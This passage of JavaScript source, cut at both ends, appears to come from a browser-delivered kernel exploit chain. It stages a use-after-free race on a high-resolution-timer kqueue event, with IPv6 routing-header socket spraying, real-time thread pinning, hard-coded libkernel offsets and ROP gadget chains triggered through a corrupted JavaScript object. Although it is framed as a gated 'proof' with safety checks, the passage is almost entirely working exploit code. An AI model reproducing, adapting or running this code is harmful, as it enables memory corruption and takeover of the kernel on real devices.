residualBudgetNs: HRT_A4_MAX_ADD_BRACKET_NS,
reusableCpuidContextsRelayoutEachTrial: true,
schedulingRestored: true, cleanupVerified: true,
verifiedAtMs: Date.now()
};
}
return { proof: PROOF, firmware: key, passed: passed,
stage: passed ? "complete" : stage,
destructiveWorkAttempted: false,
hrtObjectCreated: false, signalUsed: false,
spraySocketCreated: false,
core: core, trials: trials, tscFrequency: frequency,
processCounterFrequency: processFrequency,
processCounterMonotonic: processCounterMonotonic,
samplesCycles: samples,
maxCycles: maxCycles, maxNs: maxNs,
guardCycles: guardCycles, guardNs: guardNs,
cycleBudget: cycleBudget,
residualBudgetNs: HRT_A4_MAX_ADD_BRACKET_NS,
reusableCpuidContextsRelayoutEachTrial: true,
operationError: operationError,
pageReloadRequired: hrtPinnedPhaseUnknown,
scheduling: {
setAffinity: setAffinityResult,
setPriority: setPriorityResult,
workAffinity: workAffinity,
workPriority: workPriority,
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
restored: schedulingRestored
},
kqueueClosed: cleanupVerified,
attestation: hrtVerifiedA4DispatchGuard };
};
const hrtUafWriteProof = async function (token, baseCount, core,
sprayCount,
forcedFireCount,
goLeadCalls) {
const CLOCK_MONOTONIC = 4, EVFILT_HRT = -15;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_DISABLE = 0x0008, EV_ONESHOT = 0x0010;
const SIGWINCH = 28, EINTR = 4;
const AF_INET6 = 28, SOCK_DGRAM = 2;
const IPPROTO_IPV6 = 41, IPV6_RTHDR = 51;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const IDENT = 0x48415234;
const RTHDR_LEN = 72, FLAGS_OFF = 0x40;
const FLAGS_BEFORE = 0x11223308;
const FLAGS_AFTER = 0x11223300;
const DEFAULT_GO_LEAD_CALLS = 0;
const TARGET_RELEASE_NS = HRT_PHASE_RELEASE_MAX_NS;
if (!HRT_A4_LIVE_ENABLED)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "disabled-native-branch-and-fenced-tsc-required",
riskFired: false, kernelWriteAttempted: false,
powerCycleRequired: false };
const a4StructuralGate = hrtA4FailClosedStructuralProof();
if (!a4StructuralGate.passed)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "fail-closed-structural-gate",
structuralGate: a4StructuralGate,
riskFired: false, kernelWriteAttempted: false,
powerCycleRequired: false };
baseCount = baseCount === undefined
? HRT_PHASE_DEFAULT_RELEASE_COUNT : (baseCount | 0);
core = core === undefined ? 6 : (core | 0);
sprayCount = sprayCount === undefined ? 32 : (sprayCount | 0);
forcedFireCount = forcedFireCount === undefined
|| forcedFireCount === null
? null : (forcedFireCount | 0);
goLeadCalls = goLeadCalls === undefined
|| goLeadCalls === null
? DEFAULT_GO_LEAD_CALLS : (goLeadCalls | 0);
if (token !== "ONE-HRT-UAF-WRITE")
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "acceptance-token-required" };
if (hrtA4TransactionActive)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "timing-transaction-active" };
if (hrtPinnedPhaseUnknown)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "prior-phase-worker-unknown",
pageReloadRequired: true };
if (hrtUafWriteAttempted)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "already-attempted" };
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "deferred-kqueue-present",
heldKqs: hrtDeferredKqs.slice(0) };
if (!workerWired || !rpc || !G.POP_R9_RET)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "worker-or-gadget" };
if (typeof rpc !== "function")
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "rpc" };
if (!stubAddr.has(SYS.evf_create)
|| !stubAddr.has(SYS.evf_delete)
|| !stubAddr.has(SYS.evf_wait)
|| !stubAddr.has(SYS.evf_set))
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "evf-syscall-stub" };
if (baseCount < 200 || baseCount > 740
|| core < 0 || core >= 128
|| sprayCount < 1 || sprayCount > 48
|| goLeadCalls < 0 || goLeadCalls > 128
|| (forcedFireCount !== null
&& (forcedFireCount < 200
|| forcedFireCount > 740)))
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "arguments", baseCount: baseCount,
core: core, sprayCount: sprayCount,
forcedFireCount: forcedFireCount };
const postGoCmpTarget = hrtVerifiedMemcmpTarget();
if (!postGoCmpTarget)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "memcmp-signature" };
const windowGate = hrtVerifiedWindow;
const windowGateAgeMs = windowGate
? Date.now() - windowGate.verifiedAtMs : null;
if (!windowGate || windowGate.firmware !== key
|| windowGate.windowPlanVersion
!== HRT_WINDOW_PLAN_VERSION
|| windowGate.mode
!== "forced-no-signal-window-probe"
|| windowGate.core !== core
|| windowGate.cleanupVerified !== true
|| windowGate.schedulingRestored !== true
|| windowGate.signalMaskRestored !== true
|| windowGate.windowTimingEvidence !== true
|| windowGate.postDeadlineProven !== true
|| windowGate.nearWindowTiming !== true
|| !Number.isFinite(windowGate.pacedNs)
|| windowGate.pacedNs < 400000
|| !Number.isFinite(windowGate.preAddToDeleteNs)
|| windowGate.preAddToDeleteNs >= 430000
|| windowGateAgeMs < 0
|| windowGateAgeMs > HRT_WINDOW_GATE_TTL_MS)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "fresh-window-probe-gate-required",
requested: { firmware: key,
core: core,
mode: "forced-no-signal-window-probe",
windowTimingEvidence: true,
postDeadlineProven: true,
nearWindowTiming: true,
pacedNsAtLeast: 400000,
preAddToDeleteNsBelow: 430000,
windowPlanVersion:
HRT_WINDOW_PLAN_VERSION },
verified: windowGate,
ageMs: windowGateAgeMs,
ttlMs: HRT_WINDOW_GATE_TTL_MS };
const phaseGate = hrtVerifiedPhase;
const phaseGateAgeMs = phaseGate
? Date.now() - phaseGate.verifiedAtMs : null;
if (!phaseGate || forcedFireCount === null
|| phaseGate.firmware !== key
|| phaseGate.schedulePlanVersion
!== HRT_SCHEDULE_PLAN_VERSION
|| phaseGate.rendezvous
!== "same-core-fifo-two-evf-handoff"
|| phaseGate.count !== forcedFireCount
|| phaseGate.core !== core
|| phaseGate.workerCore !== core
|| phaseGate.leadCalls !== goLeadCalls
|| goLeadCalls !== 0
|| phaseGate.workerDelayCalls
!== HRT_WORKER_DELAY_CALLS
|| phaseGate.sameCoreHandoff !== true
|| phaseGate.handoffWaitValidated !== true
|| phaseGate.postGoValidated !== true
|| phaseGate.mainFifo !== true
|| phaseGate.workerFifo !== true
|| phaseGate.mainEntryMode
!== "js-preflight-readback"
|| phaseGate.mainRtp !== RTP
|| phaseGate.workerRtp !== HRT_WORKER_RTP
|| phaseGate.trials !== HRT_PHASE_REQUIRED_TRIALS
|| phaseGate.releaseBeforeLower !== true
|| !Number.isFinite(phaseGate.releaseMaxNs)
|| phaseGate.releaseMaxNs < 0
|| phaseGate.releaseMaxNs
> HRT_PHASE_RELEASE_MAX_NS
|| !Number.isFinite(phaseGate.paceSpreadNs)
|| phaseGate.paceSpreadNs < 0
|| phaseGate.paceSpreadNs
> HRT_PHASE_RELEASE_MAX_SPREAD_NS
|| !Number.isFinite(
phaseGate.minReleaseReserveNs)
|| phaseGate.minReleaseReserveNs
!== HRT_A4_DELETE_MIN_NS
- phaseGate.releaseMaxNs
|| phaseGate.minReleaseReserveNs
< HRT_A4_DELETE_MIN_NS
- HRT_PHASE_RELEASE_MAX_NS
|| !Number.isFinite(phaseGate.minDeltaNs)
|| !Number.isFinite(phaseGate.maxDeltaNs)
|| phaseGate.minDeltaNs < 3000
|| phaseGate.maxDeltaNs > 12000
|| phaseGate.maxDeltaNs - phaseGate.minDeltaNs > 6000
|| phaseGateAgeMs < 0
|| phaseGateAgeMs > HRT_PHASE_GATE_TTL_MS)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "fresh-pinned-phase-gate-required",
requested: { count: forcedFireCount, core: core,
leadCalls: goLeadCalls,
workerDelayCalls: HRT_WORKER_DELAY_CALLS,
releaseBeforeLower: true,
releaseMaxNs:
HRT_PHASE_RELEASE_MAX_NS,
paceSpreadNs:
HRT_PHASE_RELEASE_MAX_SPREAD_NS,
minReleaseReserveNs:
HRT_A4_DELETE_MIN_NS
- HRT_PHASE_RELEASE_MAX_NS,
trials: HRT_PHASE_REQUIRED_TRIALS,
firmware: key,
schedulePlanVersion:
HRT_SCHEDULE_PLAN_VERSION },
verified: phaseGate, ageMs: phaseGateAgeMs };
const dispatchGuardGate = hrtVerifiedA4DispatchGuard;
const dispatchGuardAgeMs = dispatchGuardGate
? Date.now() - dispatchGuardGate.verifiedAtMs : null;
if (!dispatchGuardGate
|| dispatchGuardGate.firmware !== key
|| dispatchGuardGate.planVersion
!== HRT_A4_DISPATCH_GUARD_PLAN_VERSION
|| dispatchGuardGate.mode
!== "null-kevent-return-conservative-superset"
|| dispatchGuardGate.core !== core
|| dispatchGuardGate.mainRtp !== RTP
|| dispatchGuardGate.priorityType !== RTP_PRIO_FIFO
|| dispatchGuardGate.processCounterFrequency
!== dispatchGuardGate.tscFrequency
|| dispatchGuardGate.processCounterMonotonic !== true
|| dispatchGuardGate
.reusableCpuidContextsRelayoutEachTrial !== true
|| dispatchGuardGate.trials
< HRT_A4_DISPATCH_GUARD_MIN_TRIALS
|| !Number.isSafeInteger(
dispatchGuardGate.guardCycles)
|| dispatchGuardGate.guardCycles < 1
|| !Number.isSafeInteger(
dispatchGuardGate.cycleBudget)
|| dispatchGuardGate.guardCycles
>= dispatchGuardGate.cycleBudget
|| !Number.isFinite(dispatchGuardGate.guardNs)
|| dispatchGuardGate.guardNs < 1
|| dispatchGuardGate.guardNs
>= HRT_A4_MAX_ADD_BRACKET_NS
|| dispatchGuardGate.schedulingRestored !== true
|| dispatchGuardGate.cleanupVerified !== true
|| dispatchGuardAgeMs < 0
|| dispatchGuardAgeMs
> HRT_A4_DISPATCH_GUARD_TTL_MS)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "fresh-dispatch-guard-required",
requested: { core: core,
trials: HRT_A4_DISPATCH_GUARD_MIN_TRIALS,
firmware: key,
planVersion:
HRT_A4_DISPATCH_GUARD_PLAN_VERSION,
residualBudgetNs:
HRT_A4_MAX_ADD_BRACKET_NS },
verified: dispatchGuardGate,
ageMs: dispatchGuardAgeMs,
ttlMs: HRT_A4_DISPATCH_GUARD_TTL_MS };
const attestedArmBracketNs
= Number.isFinite(windowGate.preAddToDeleteNs)
&& Number.isFinite(windowGate.pacedNs)
? windowGate.preAddToDeleteNs - windowGate.pacedNs
: NaN;
const attestedResidualUseNs = attestedArmBracketNs
+ dispatchGuardGate.guardNs;
if (!Number.isFinite(attestedArmBracketNs)
|| attestedArmBracketNs < 0
|| !Number.isFinite(attestedResidualUseNs)
|| attestedResidualUseNs > 24000)
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "attested-add-dispatch-window-not-viable",
riskFired: false, hrtObjectCreated: false,
attestedArmBracketNs: attestedArmBracketNs,
dispatchGuardNs: dispatchGuardGate.guardNs,
residualUseNs: attestedResidualUseNs,
requiredMaximumNs: 24000,
absoluteWindowNs: HRT_A4_MAX_ADD_BRACKET_NS };
hrtVerifiedPhase = null;
hrtVerifiedWindow = null;
hrtVerifiedA4DispatchGuard = null;
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const bytesHex = function (a, n) {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
};
const readI32 = function (a) {
try { return a.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const readNs = function (a) {
try {
const lo = a.dv.getUint32(0, true) >>> 0;
const hi = a.dv.getInt32(4, true);
const ns = a.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const qwordNumber = function (v) {
const n = (v.hi >>> 0) * 0x100000000
+ (v.lo >>> 0);
return Number.isSafeInteger(n) ? n : null;
};
const qwordGreater = function (a, b) {
return (a.hi >>> 0) > (b.hi >>> 0)
|| ((a.hi >>> 0) === (b.hi >>> 0)
&& (a.lo >>> 0) > (b.lo >>> 0));
};
const qwordAt = function (b, at) {
return { lo: b.dv.getUint32(at, true) >>> 0,
hi: b.dv.getUint32(at + 4, true) >>> 0 };
};
const qwordDelta = function (a, b) {
const alo = a.lo >>> 0, blo = b.lo >>> 0;
const lo = (alo - blo) >>> 0;
const borrow = alo < blo ? 1 : 0;
const hi = ((a.hi >>> 0) - (b.hi >>> 0)
- borrow) >>> 0;
if (hi > 0x1fffff) return null;
const n = hi * 0x100000000 + lo;
return Number.isSafeInteger(n) ? n : null;
};
let tscFrequencyCall = null, processFrequencyCall = null;
let tscFrequency = null, processFrequency = null;
let processCounterBefore = null, processCounterAfter = null;
let tscLowerCycles = null, tscNominalUpperCycles = null;
let tscUpperCycles = null;
try {
tscFrequencyCall = callAddr(
libkernelBase.add32(0x0bb0));
processFrequencyCall = callAddr(
libkernelBase.add32(0x162a0));
processCounterBefore = callAddr(
libkernelBase.add32(0x14e30));
processCounterAfter = callAddr(
libkernelBase.add32(0x14e30));
tscFrequency = qwordNumber(tscFrequencyCall);
processFrequency = qwordNumber(processFrequencyCall);
if (tscFrequency === null || tscFrequency < 100000000
|| tscFrequency > 5000000000
|| processFrequency !== tscFrequency
|| dispatchGuardGate.tscFrequency !== tscFrequency
|| !qwordGreater(processCounterAfter,
processCounterBefore))
throw new Error("implausible-tsc-frequency");
tscLowerCycles = Math.ceil(tscFrequency
* HRT_A4_DELETE_MIN_NS / 1000000000);
tscNominalUpperCycles = Math.floor(tscFrequency
* HRT_A4_DELETE_MAX_NS / 1000000000);
tscUpperCycles = tscNominalUpperCycles
- dispatchGuardGate.guardCycles;
if (!Number.isSafeInteger(tscLowerCycles)
|| !Number.isSafeInteger(tscNominalUpperCycles)
|| !Number.isSafeInteger(tscUpperCycles)
|| dispatchGuardGate.cycleBudget
!== tscNominalUpperCycles - tscLowerCycles
|| tscLowerCycles < 1
|| tscUpperCycles <= tscLowerCycles
|| tscUpperCycles > 0xffffffff)
throw new Error("invalid-tsc-cycle-window");
} catch (e) {
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: "tsc-frequency-preflight",
error: (e && e.message) ? e.message : String(e),
structuralGate: a4StructuralGate,
riskFired: false, kernelWriteAttempted: false,
powerCycleRequired: false };
}
const waitTask = async function (task, ms) {
let done = false, value = null;
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) { setTimeout(resolve, ms); })
]);
return { done: done, value: value };
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const sa = alloc(0x20), oldSa = alloc(0x20);
const sigMask = alloc(0x10), tid = alloc(8);
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), savedPrio = alloc(8);
const workPrio = alloc(8), checkPrio = alloc(8);
const mainNativeWorkMask = alloc(0x10);
const mainNativeRestoredMask = alloc(0x10);
const mainNativeWorkPrio = alloc(8);
const mainNativeRestoredPrio = alloc(8);
const bt = alloc(0x10), addKev = alloc(0x20);
const deleteKev = alloc(0x20);
const rthdr = alloc(RTHDR_LEN), out = alloc(RTHDR_LEN);
const outLen = alloc(4), nativeReady = alloc(8);
const workerPostGo = alloc(8), postGoZero = alloc(8);
const mainPostGoCmp = alloc(8), finalPostGoCmp = alloc(8);
const evfName = alloc(0x10), evfOutPattern = alloc(8);
const evfWaitRc = alloc(8);
const evfSetRc = alloc(8);
const workerDoneWord = alloc(8), workerKillRc = [];
const workerGateStage = alloc(8);
const workerKillAttempted = alloc(8);
const workerKillReturned = alloc(8);
const workerSignalSuppressed = alloc(8);
const addRc = alloc(8), deleteRc = alloc(8);
const hrtAddedWord = alloc(8), deleteSelectedWord = alloc(8);
const deleteReturnedWord = alloc(8), nativeAbortReason = alloc(8);
const tscRecord = alloc(0x40), tscCounter = alloc(0x10);
const drainReq = alloc(0x10), drainRem = alloc(0x10);
const workerSignalTs = [alloc(0x10), alloc(0x10)];
const workerClockRc = [alloc(8), alloc(8)];
const workerSavedMask = alloc(0x10);
const workerOneMask = alloc(0x10);
const workerCheckMask = alloc(0x10);
const workerRestoredMask = alloc(0x10);
const workerSavedPrio = alloc(8);
const workerWorkPrio = alloc(8);
const workerCheckPrio = alloc(8);
const workerRestoredPrio = alloc(8);
const workerReadRc = alloc(8), workerPinRc = alloc(8);
const workerPinCheckRc = alloc(8), workerRestoreRc = alloc(8);
const workerRestoreCheckRc = alloc(8);
const workerReadPrioRc = alloc(8), workerPinPrioRc = alloc(8);
const workerPinPrioCheckRc = alloc(8);
const workerRestorePrioRc = alloc(8);
const workerRestorePrioCheckRc = alloc(8);
const workerReadDone = alloc(8), workerPinDone = alloc(8);
const workerRestoreDone = alloc(8);
const sprayRc = [], ts = [], clockRc = [];
const nativeAffRc = alloc(8), nativePrioRc = alloc(8);
const nativeAffCheckRc = alloc(8), nativePrioCheckRc = alloc(8);
const mainSetAffRc = alloc(8), mainSetPrioRc = alloc(8);
const mainSetAffCheckRc = alloc(8);
const mainSetPrioCheckRc = alloc(8);
const sink = alloc(8);
for (let i = 0; i < 4; i++) {
ts.push(alloc(0x10)); clockRc.push(alloc(8));
}
for (let i = 0; i < sprayCount; i++) sprayRc.push(alloc(8));
workerKillRc.push(alloc(8));
const all = [sa, oldSa, sigMask, tid, savedMask, oneMask,
checkMask, savedPrio, workPrio, checkPrio,
mainNativeWorkMask, mainNativeRestoredMask,
mainNativeWorkPrio, mainNativeRestoredPrio, bt, addKev,
deleteKev, rthdr, out, outLen, nativeReady,
workerPostGo, postGoZero, mainPostGoCmp, finalPostGoCmp,
evfName, evfOutPattern,
evfWaitRc, evfSetRc,
workerDoneWord, workerGateStage, workerKillAttempted,
workerKillReturned, workerSignalSuppressed,
addRc, deleteRc, hrtAddedWord,
deleteSelectedWord, deleteReturnedWord,
nativeAbortReason, tscRecord, tscCounter,
drainReq, drainRem,
nativeAffRc,
nativePrioRc, nativeAffCheckRc, nativePrioCheckRc,
mainSetAffRc, mainSetPrioRc, mainSetAffCheckRc,
mainSetPrioCheckRc, sink, workerSavedMask,
workerOneMask, workerCheckMask, workerRestoredMask,
workerSavedPrio, workerWorkPrio, workerCheckPrio,
workerRestoredPrio, workerReadRc, workerPinRc,
workerPinCheckRc, workerRestoreRc,
workerRestoreCheckRc, workerReadPrioRc,
workerPinPrioRc, workerPinPrioCheckRc,
workerRestorePrioRc, workerRestorePrioCheckRc,
workerReadDone, workerPinDone,
workerRestoreDone].concat(workerKillRc).concat(sprayRc)
.concat(ts).concat(clockRc).concat(workerSignalTs)
.concat(workerClockRc);
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
for (let i = 0; i < clockRc.length; i++)
clockRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
addRc.dv.setUint32(0, 0x7f7f7f7f, true);
deleteRc.dv.setUint32(0, 0x7f7f7f7f, true);
tscCounter.dv.setUint32(0, HRT_A4_TSC_HARD_CAP, true);
for (let i = 0; i < workerClockRc.length; i++)
workerClockRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
workerReadRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerPinRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerPinCheckRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerRestoreRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerRestoreCheckRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerReadPrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerPinPrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerPinPrioCheckRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerRestorePrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
workerRestorePrioCheckRc.dv.setUint32(0, 0x7f7f7f7f, true);
[evfWaitRc, evfSetRc, nativeAffRc, nativePrioRc,
nativeAffCheckRc, nativePrioCheckRc,
mainSetAffRc, mainSetPrioRc, mainSetAffCheckRc,
mainSetPrioCheckRc, mainPostGoCmp,
finalPostGoCmp].forEach(function (a) {
a.dv.setUint32(0, 0x7f7f7f7f, true);
});
for (let i = 0; i < sprayRc.length; i++)
sprayRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
for (let i = 0; i < workerKillRc.length; i++)
workerKillRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
put(sa.dv, 0, G.POP_RAX_RET.add32(1));
sa.dv.setUint32(8, 0, true);
bt.dv.setUint32(8, 0xeb1c432c, true);
bt.dv.setUint32(12, 0x001a36e2, true);
const initKev = function (rec, flags, data) {
rec.dv.setUint32(0, IDENT, true);
rec.dv.setInt16(8, EVFILT_HRT, true);
rec.dv.setUint16(10, flags, true);
if (data) put(rec.dv, 16, data);
};
initKev(addKev, EV_ADD | EV_ONESHOT | EV_DISABLE, bt.addr);
initKev(deleteKev, EV_DELETE, 0);
drainReq.dv.setUint32(8, 2000000, true);
rthdr.dv.setUint8(1, 8);
rthdr.dv.setUint8(2, 0);
rthdr.dv.setUint8(3, 4);
for (let o = 8; o + 4 <= RTHDR_LEN; o += 4)
rthdr.dv.setUint32(o, 0x51525354, true);
rthdr.dv.setUint32(FLAGS_OFF, FLAGS_BEFORE, true);
const getAffinity = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyAttrs = function (mask, prio) {
const ar = getAffinity(checkMask), pr = getPriority(checkPrio);
return { affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, prio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4) };
};
const sockets = [];
let kq = -1, evf = -1, installed = false, syncTask = null;
let workerResult = null, riskFired = false, chainReturned = false;
let cleanupDeferred = false, winner = -1, readbackRounds = 0;
let pageReloadRequired = false;
let winnerIndices = [];
let calibration = null, fireCount = baseCount;
let savedRead = null, requestedReadback = null;
let savedAffValid = false, savedPrioValid = false;
let mainSchedulingTouched = false;
let mainSchedulingVerified = false;
let mainSetAffinityResult = null;
let mainSetPriorityResult = null;
let mainPreflightAffinityResult = null;
let mainPreflightPriorityResult = null;
let mainPreflightAffinityMatches = false;
let mainPreflightPriorityMatches = false;
let restoreAffinity = null, restorePriority = null;
let restoredReadback = null, stage = null, operationError = null;
let workerComplete = false, drainResult = null;
let taskBarrier = null, taskBarrierPassed = false;
let taskKnownDone = false;
let workerCore = -1, workerSavedValid = false;
let workerTaskDispatched = false;
let workerAffinityChanged = false, workerPinned = false;
let workerPinnedMask = null;
let workerReadResult = null, workerReadTask = null;
let workerSchedulingRestored = false;
let workerReadCtx = null;
let riskCtx = null, workerRiskCtx = null;
let workerSelectedGateCtx = null;
let workerReturnedGateCtx = null;
let workerSignalCtx = null, workerNoSignalCtx = null;
let postAddCtx = null, pacingCtx = null;
let rendezvousCtx = null, deadlineCtx = null;
let upperDeadlineCtx = null, finalRendezvousCtx = null;
let finalUpperCtx = null, finalLateAbortCtx = null;
let deleteCtx = null;
let preHrtAbortCtx = null, postHrtAbortCtx = null;
let nativeHrtAdded = false, nativeDeleteSelected = false;
let nativeDeleteReturned = false, nativeAbortCode = 0;
let preHrtAbort = false, postHrtAbort = false;
let a4PlanAudit = null;
const closeSockets = function () {
let cleared = 0, closed = 0;
for (let i = 0; i < sockets.length; i++) {
try {
if (sc(SYS.setsockopt, sockets[i], IPPROTO_IPV6,
IPV6_RTHDR, 0, 0).i32 === 0) cleared++;
} catch (_) {}
try { if (sc(SYS.close, sockets[i]).i32 === 0) closed++; }
catch (_) {}
}
return { cleared: cleared, closed: closed,
total: sockets.length };
};
let socketCleanup = null, kqCleanup = null, handlerCleanup = null;
let evfCleanup = null;
hrtA4TransactionActive = true;
try {
let r = sc(SYS.sigprocmask, 0, 0, sigMask.addr).i32;
const mask0 = sigMask.dv.getUint32(0, true) >>> 0;
if (r !== 0 || (mask0 & 0x08000000)) {
stage = "signal-mask";
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: stage, rc: r,
sigwinchBlocked: !!(mask0 & 0x08000000) };
}
r = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (r !== 0 || !mainTid) {
stage = "thr-self";
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: stage, rc: r, mainTid: mainTid };
}
r = sc(SYS.thr_kill, mainTid, 0).i32;
if (r !== 0) {
stage = "thr-kill-preflight";
return { proof: "HRT-UAF-WRITE-A4", passed: false,
stage: stage, rc: r, errno: getErrno() };
}
savedRead = { affinity: getAffinity(savedMask),
priority: null };
savedAffValid = savedRead.affinity.rc === 0;
savedRead.priority = getPriority(savedPrio);
savedPrioValid = savedRead.priority.rc === 0;
if (savedRead.affinity.rc !== 0 || savedRead.priority.rc !== 0) {
stage = "save-scheduling"; throw new Error(stage);
}
let anyCore = false;
for (let i = 0; i < 16; i++)
anyCore = anyCore || savedMask.u8[i] !== 0;
const coreAllowed = !!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!anyCore || !coreAllowed) {
stage = "core-not-in-saved-mask"; throw new Error(stage);
}
workerReadCtx = makeCtx("hrt-a4-worker-aff-read", 0x4000);
if (!workerReadCtx) {
stage = "worker-affinity-read-context";
throw new Error(stage);
}
let wa = chain(workerReadCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerReadRc.addr)
.args([RTP_LOOKUP, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerReadPrioRc.addr)
.store(workerReadDone.addr, 1);
let waDone = wa.end();
layout(workerReadCtx, waDone.insts, waDone.targetIdx);
workerReadTask = rpc("fire", workerReadCtx.S.low,
workerReadCtx.S.hi);
workerReadResult = await waitTask(workerReadTask, 1000);
if (!workerReadResult.done)
workerReadResult = await waitTask(workerReadTask, 2200);
if (!workerReadResult.done) {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
stage = "worker-scheduling-read-unknown";
throw new Error(stage);
}
workerSavedValid = !!workerReadResult
&& workerReadResult.done
&& (p.read4(workerReadDone.addr) >>> 0) === 1
&& readI32(workerReadRc) === 0
&& readI32(workerReadPrioRc) === 0;
if (!workerSavedValid) {
stage = "worker-affinity-read";
throw new Error(stage);
}
workerCore = core;
if (!(workerSavedMask.u8[(core / 8) | 0]
& (1 << (core & 7)))) {
stage = "worker-core-not-allowed";
throw new Error(stage);
}
workerOneMask.u8[(workerCore / 8) | 0]
= 1 << (workerCore & 7);
workerWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workerWorkPrio.dv.setUint16(2, HRT_WORKER_RTP, true);
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workPrio.dv.setUint16(2, RTP, true);
for (let i = 0; i < sprayCount; i++) {
const fd = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (fd < 0) { stage = "spray-socket"; throw new Error(stage); }
sockets.push(fd);
}
kq = sc(SYS.kqueue).i32;
if (kq < 0) { stage = "kqueue"; throw new Error(stage); }
evf = sc(SYS.evf_create, evfName.addr, 0, 0).i32;
if (evf < 0) { stage = "evf-create"; throw new Error(stage); }
if (forcedFireCount !== null) {
calibration = {
proof: "HRT-FORCED-PHASE-RELEASE-COUNT",
passed: true,
destructiveWorkAttempted: false,
count: forcedFireCount
};
fireCount = forcedFireCount;
} else {
calibration = hrtNativePacerProof(baseCount);
if (!calibration || !calibration.passed
|| !calibration.netP50Ns
|| calibration.netP50Ns <= 0) {
stage = "calibration"; throw new Error(stage);
}
fireCount = Math.round(baseCount * TARGET_RELEASE_NS
/ calibration.netP50Ns);
}
if (fireCount < 200 || fireCount > 740) {
stage = "calibrated-count-out-of-range";
throw new Error(stage);
}
const T = {
popRax: g(off.wk_POP_RAX_RET),
popRcx: g(off.wk_POP_RCX_RET),
popRdx: g(off.wk_POP_RDX_RET),
popRdi: g(off.wk_POP_RDI_RET),
popRsi: g(off.wk_POP_RSI_RET),
popRsp: g(0x6f017),
